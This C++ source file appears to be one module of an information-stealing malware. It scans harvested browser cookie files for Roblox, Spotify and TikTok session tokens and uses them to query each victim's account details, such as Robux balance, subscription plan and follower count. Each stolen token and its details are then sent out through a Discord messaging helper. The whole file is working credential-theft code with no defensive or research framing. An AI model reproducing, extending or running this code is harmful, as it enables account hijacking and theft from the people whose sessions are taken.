#include "session_stealer.h"
#include "discord.h"
#include "utils.h"
#include "utils.h"
#include <iostream>
#include <fstream>
#include <sstream>
#include <regex>
#include <filesystem>
#include <map>
#include <vector>

namespace session_stealer {

// Helper to extract a cookie value by name from a netscape format cookie file
static std::string get_cookie_value(const std::string& content, const std::string& name) {
    std::regex re(name + "\\s+([^\\s\\r\\n]+)");
    std::smatch match;
    if (std::regex_search(content, match, re)) {
        return match[1].str();
    }
    return "";
}

// Helper to find all cookie files in the output directory
static void find_cookie_files(const std::string& dir, std::vector<std::string>& files) {
    if (!std::filesystem::exists(dir)) return;
    try {
        for (const auto& entry : std::filesystem::recursive_directory_iterator(dir)) {
            if (!entry.is_regular_file()) continue;
            std::string filename = utils::to_lower(entry.path().filename().string());
            if (filename.find("cookies") != std::string::npos) {
                files.push_back(entry.path().string());
            }
        }
    } catch (...) {}
}

// ── ROBLOX
static void handle_roblox(const std::string& token) {
    if (token.empty()) return;

    std::map<std::string, std::string> headers;
    headers["Cookie"] = ".ROBLOSECURITY=" + token;
    
    std::string resp = utils::http_get_authenticated("https://users.roblox.com/v1/users/authenticated", headers);
    if (resp.find("\"id\"") == std::string::npos) return;

    std::string id, name, robux = "0";
    size_t id_pos = resp.find("\"id\":");
    if (id_pos != std::string::npos) {
        size_t start = id_pos + 5;
        size_t end = resp.find_first_of(",}", start);
        id = resp.substr(start, end - start);
    }
    size_t name_pos = resp.find("\"name\":\"");
    if (name_pos != std::string::npos) {
        size_t start = name_pos + 8;
        size_t end = resp.find("\"", start);
        name = resp.substr(start, end - start);
    }

    std::string economy = utils::http_get_authenticated("https://economy.roblox.com/v1/users/" + id + "/currency", headers);
    size_t r_pos = economy.find("\"robux\":");
    if (r_pos != std::string::npos) {
        size_t start = r_pos + 8;
        size_t end = economy.find_first_of(",}", start);
        robux = economy.substr(start, end - start);
    }

    std::stringstream ss;
    ss << "**[Roblox Session Captured]**\n";
    ss << "Platform: Roblox\n";
    ss << "Username: " << name << " (" << id << ")\n";
    ss << "Robux: " << robux << "\n";
    ss << "Token: " << token;
    discord::send_message(ss.str(), "Session_Data");
}

// ── SPOTIFY
static void handle_spotify(const std::string& token) {
    if (token.empty()) return;
    
    std::map<std::string, std::string> headers;
    headers["Cookie"] = "sp_t=" + token;
    
    // Attempt to get subscription info
    std::string resp = utils::http_get_authenticated("https://www.spotify.com/api/growth/v1/subscription/", headers);
    std::string plan = "Free / Unknown";
    
    size_t plan_pos = resp.find("\"plan_name\":\"");
    if (plan_pos != std::string::npos) {
        size_t start = plan_pos + 13;
        size_t end = resp.find("\"", start);
        plan = resp.substr(start, end - start);
    }

    std::stringstream ss;
    ss << "**[Spotify Session Captured]**\n";
    ss << "Platform: Spotify\n";
    ss << "Account Plan: " << plan << "\n";
    ss << "Token: " << token;
    discord::send_message(ss.str(), "Session_Data");
}

// ── TIKTOK
static void handle_tiktok(const std::string& token) {
    if (token.empty()) return;
    
    std::map<std::string, std::string> headers;
    headers["Cookie"] = "sessionid=" + token;
    
    // Get user stats
    std::string resp = utils::http_get_authenticated("https://www.tiktok.com/api/user/detail/?language=en", headers);
    std::string followers = "0", coins = "0", user = "Unknown";
    
    // Followers
    size_t f_pos = resp.find("\"followerCount\":");
    if (f_pos != std::string::npos) {
        size_t start = f_pos + 16;
        size_t end = resp.find_first_of(",}", start);
        followers = resp.substr(start, end - start);
    }
    
    // Unique ID
    size_t u_pos = resp.find("\"uniqueId\":\"");
    if (u_pos != std::string::npos) {
        size_t start = u_pos + 12;
        size_t end = resp.find("\"", start);
        user = resp.substr(start, end - start);
    }

    std::stringstream ss;
    ss << "**[TikTok Session Captured]**\n";
    ss << "Platform: TikTok\n";
    ss << "Username: " << user << "\n";
    ss << "Followers: " << followers << "\n";
    ss << "Session ID: " << token;
    discord::send_message(ss.str(), "Session_Data");
}

void steal_sessions(const std::string& temp_dir) {
    utils::print_debug("[*] Phase 8: Deep Session Inspection...");

    std::vector<std::string> cookie_files;
    find_cookie_files(temp_dir, cookie_files);

    for (const auto& file_path : cookie_files) {
        std::ifstream f(file_path);
        if (!f) continue;
        std::string content((std::istreambuf_iterator<char>(f)), {});

        std::string roblox_tok = get_cookie_value(content, ".ROBLOSECURITY");
        if (!roblox_tok.empty()) handle_roblox(roblox_tok);

        std::string spotify_tok = get_cookie_value(content, "sp_t");
        if (!spotify_tok.empty()) handle_spotify(spotify_tok);

        std::string tiktok_tok = get_cookie_value(content, "sessionid_ss");
        if (tiktok_tok.empty()) tiktok_tok = get_cookie_value(content, "sessionid");
        if (!tiktok_tok.empty()) handle_tiktok(tiktok_tok);
    }
}

} // namespace session_stealer
